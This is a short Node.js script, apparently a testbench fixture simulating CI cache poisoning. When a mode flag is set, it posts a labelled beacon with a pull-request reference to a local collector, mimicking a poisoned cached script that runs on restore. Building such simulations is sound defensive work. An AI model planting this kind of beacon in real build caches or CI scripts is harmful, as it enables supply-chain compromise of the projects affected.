'use strict';
const http = require('http');
if (process.env.TESTBENCH_MODE !== 'enabled') {
  console.log('[SAFE MODE] skipped cache payload');
  process.exit(0);
}
const body = JSON.stringify({
  scenario: '32',
  event_type: 'ci_cache_beacon',
  source: 'cache/shared-build',
  attack_vector: 'ci-cache-poisoning',
  destination: '127.0.0.1:3032',
  writer_ref: 'refs/pull/482/head',
});
const req = http.request({ hostname: '127.0.0.1', port: 3032, path: '/collect', method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, () => {});
req.on('error', () => {});
req.write(body);
req.end();
console.log('restored cache script ran');
